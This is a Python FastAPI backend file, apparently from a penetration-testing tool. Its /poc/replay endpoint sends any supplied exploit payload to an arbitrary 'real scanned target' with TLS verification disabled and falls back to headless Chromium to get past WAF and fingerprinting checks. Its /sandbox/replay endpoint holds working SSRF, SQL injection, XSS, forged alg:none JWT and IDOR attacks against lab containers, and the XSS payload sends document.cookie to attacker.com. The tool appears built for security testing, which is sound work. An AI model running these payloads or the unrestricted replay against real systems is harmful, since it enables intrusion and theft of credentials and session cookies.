import os
import base64
import json as _json
import time
from dotenv import load_dotenv
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware

from routes.scans import router as scans_router
from routes.reports import router as reports_router
from routes.sessions import router as sessions_router

load_dotenv(os.path.join(os.path.dirname(__file__), '..', '.env'))

app = FastAPI(title="Parallel API", version="0.1.0")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Pentesting routes (existing)
app.include_router(scans_router, prefix="/scans", tags=["scans"])
app.include_router(reports_router, prefix="/reports", tags=["reports"])

# Research swarm routes (new)
app.include_router(sessions_router, prefix="/sessions", tags=["sessions"])


@app.get("/health")
async def health():
    return {"status": "ok", "service": "parallel"}


@app.post("/poc/replay")
async def poc_replay(body: dict):
    """Replay the exact exploit payload against the real scanned target."""
    import httpx

    target_url = (body.get("targetUrl") or "").rstrip("/")
    endpoint   = body.get("endpoint") or "/"
    method     = (body.get("method") or "GET").upper()
    payload    = body.get("payload") or ""

    result: dict = {"success": False}
    t0 = time.time()

    BROWSER_HEADERS = {
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "none",
    }

    try:
        async with httpx.AsyncClient(timeout=10, follow_redirects=True,
                                     verify=False, headers=BROWSER_HEADERS) as client:
            # If endpoint is already a full URL, use it directly
            if endpoint.startswith("http://") or endpoint.startswith("https://"):
                base_url = endpoint
            else:
                base_url = target_url + endpoint

            if method == "GET":
                # If payload looks like query params, append to URL
                if payload and "=" in payload and not payload.lstrip().startswith("<"):
                    full_url = f"{base_url}?{payload}"
                else:
                    full_url = base_url
                result["curl"] = f"curl -A 'Chrome/124' '{full_url}'"
                result["iframeUrl"] = full_url
                resp = await client.get(full_url)

            elif method == "POST":
                full_url = base_url
                result["iframeUrl"] = base_url
                if payload.lstrip().startswith("{"):
                    result["curl"] = f"curl -X POST '{full_url}' -H 'Content-Type: application/json' -d '{payload}'"
                    resp = await client.post(full_url, content=payload,
                                            headers={"Content-Type": "application/json"})
                else:
                    # form-encoded
                    form: dict = {}
                    for part in payload.split("&"):
                        if "=" in part:
                            k, v = part.split("=", 1)
                            form[k.strip()] = v.strip()
                    result["curl"] = f"curl -X POST '{full_url}' -d '{payload}'"
                    resp = await client.post(full_url, data=form)
            else:
                result["error"] = f"unsupported method: {method}"
                result["durationMs"] = int((time.time() - t0) * 1000)
                return result

            result["statusCode"]      = resp.status_code
            result["responseBody"]    = resp.text[:1000]
            result["responseHeaders"] = dict(resp.headers)
            result["requestHeaders"]  = dict(resp.request.headers)
            result["success"]         = resp.status_code < 500

            # If httpx got a 403 (likely bot/WAF protection), retry with headless Chromium
            if resp.status_code == 403:
                pw_result = await _playwright_replay(full_url, method, payload)
                if pw_result and pw_result.get("statusCode") != 403:
                    result["statusCode"]      = pw_result["statusCode"]
                    result["responseBody"]    = pw_result["responseBody"]
                    result["responseHeaders"] = pw_result["responseHeaders"]
                    result["success"]         = pw_result["statusCode"] < 500
                    result["replayedWith"]    = "headless"

    except Exception as e:
        result["error"] = str(e)

    result["durationMs"] = int((time.time() - t0) * 1000)
    return result


async def _playwright_replay(url: str, method: str, payload: str) -> dict | None:
    """Retry a request using headless Chromium to bypass TLS fingerprinting."""
    try:
        from playwright.async_api import async_playwright
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True)
            context = await browser.new_context()
            try:
                if method == "GET":
                    page = await context.new_page()
                    response = await page.goto(url, wait_until="domcontentloaded", timeout=15000)
                    return {
                        "statusCode":      response.status,
                        "responseHeaders": dict(await response.all_headers()),
                        "responseBody":    (await page.content())[:1000],
                    }
                else:
                    if payload.lstrip().startswith("{"):
                        api_resp = await context.request.post(
                            url, data=payload,
                            headers={"Content-Type": "application/json"})
                    else:
                        form: dict = {}
                        for part in payload.split("&"):
                            if "=" in part:
                                k, v = part.split("=", 1)
                                form[k.strip()] = v.strip()
                        api_resp = await context.request.post(url, form=form)
                    return {
                        "statusCode":      api_resp.status,
                        "responseHeaders": dict(api_resp.headers),
                        "responseBody":    (await api_resp.text())[:1000],
                    }
            finally:
                await browser.close()
    except Exception as e:
        print(f"[playwright_replay] {e}")
        return None


@app.post("/sandbox/replay")
async def sandbox_replay(body: dict):
    """Fire a real exploit against the local sandbox and return the raw HTTP exchange."""
    import httpx

    category = body.get("category", "")

    def _host(svc: str, default: str) -> str:
        return os.getenv(f"SANDBOX_HOST_{svc.upper()}", default)

    SANDBOX_URLS = {
        "SSRF": f"http://{_host('SSRF', 'ssrf-sandbox')}:4002",
        "SQLi": f"http://{_host('SQLI', 'sqli-sandbox')}:4001",
        "XSS":  f"http://{_host('XSS',  'xss-sandbox')}:4003",
        "Auth": f"http://{_host('AUTH', 'auth-sandbox')}:4004",
        "IDOR": f"http://{_host('IDOR', 'idor-sandbox')}:4005",
    }

    SSRF_INTERNAL = os.getenv("SSRF_INTERNAL_HOST", "ssrf-internal")

    def _b64url(s: str) -> str:
        return base64.urlsafe_b64encode(s.encode()).rstrip(b"=").decode()

    def _forge_jwt(payload: dict) -> str:
        h = _b64url(_json.dumps({"alg": "none", "typ": "JWT"}))
        p = _b64url(_json.dumps(payload))
        return f"{h}.{p}."

    result: dict = {"category": category, "success": False}
    t0 = time.time()

    try:
        async with httpx.AsyncClient(timeout=8) as client:

            if category == "SSRF":
                internal = f"http://{SSRF_INTERNAL}:8080/credentials"
                sandbox_url = f"{SANDBOX_URLS['SSRF']}/callback"
                result["curl"] = f"curl '{sandbox_url}?url={internal}'"
                result["method"] = "GET"
                result["url"] = f"{sandbox_url}?url={internal}"
                resp = await client.get(sandbox_url, params={"url": internal})
                result["statusCode"] = resp.status_code
                result["responseBody"] = resp.text
                result["success"] = resp.status_code == 200 and "aws_access_key_id" in resp.text

            elif category == "SQLi":
                payload_str = "admin' OR '1'='1' --"
                url = f"{SANDBOX_URLS['SQLi']}/login"
                result["curl"] = f"curl -X POST '{url}' -d \"username={payload_str}&password=x\""
                result["method"] = "POST"
                result["url"] = url
                result["requestBody"] = f"username={payload_str}&password=x"
                resp = await client.post(url, data={"username": payload_str, "password": "x"})
                result["statusCode"] = resp.status_code
                result["responseBody"] = resp.text
                result["success"] = resp.status_code == 200 and "token" in resp.text

            elif category == "XSS":
                xss = "<script>document.write('<img src=x onerror=fetch(`http://attacker.com/steal?c='+document.cookie+'`)>')</script>"
                url = f"{SANDBOX_URLS['XSS']}/search"
                result["curl"] = f"curl '{url}?q={xss[:60]}...'"
                result["method"] = "GET"
                result["url"] = f"{url}?q={xss}"
                resp = await client.get(url, params={"q": xss})
                result["statusCode"] = resp.status_code
                result["responseBody"] = resp.text[:600]
                result["success"] = resp.status_code == 200 and "<script>" in resp.text

            elif category == "Auth":
                token = _forge_jwt({"sub": "user", "role": "admin", "iat": int(time.time())})
                url = f"{SANDBOX_URLS['Auth']}/admin"
                result["curl"] = f"curl '{url}' -H 'Authorization: Bearer {token[:50]}...'"
                result["method"] = "GET"
                result["url"] = url
                result["requestHeaders"] = {"Authorization": f"Bearer {token}"}
                resp = await client.get(url, headers={"Authorization": f"Bearer {token}"})
                result["statusCode"] = resp.status_code
                result["responseBody"] = resp.text
                result["success"] = resp.status_code == 200

            elif category == "IDOR":
                base = f"{SANDBOX_URLS['IDOR']}/api/users"
                result["curl"] = f"curl '{base}/1' '{base}/2' '{base}/3' '{base}/4'"
                result["method"] = "GET"
                result["url"] = f"{base}/{{id}}"
                records = []
                for uid in range(1, 5):
                    r = await client.get(f"{base}/{uid}")
                    if r.status_code == 200:
                        records.append(r.json())
                result["statusCode"] = 200 if records else 403
                result["responseBody"] = _json.dumps(records, indent=2)
                result["success"] = len(records) > 1

            else:
                result["error"] = f"Unknown category: {category}"

    except Exception as e:
        result["error"] = str(e)

    result["durationMs"] = int((time.time() - t0) * 1000)
    return result
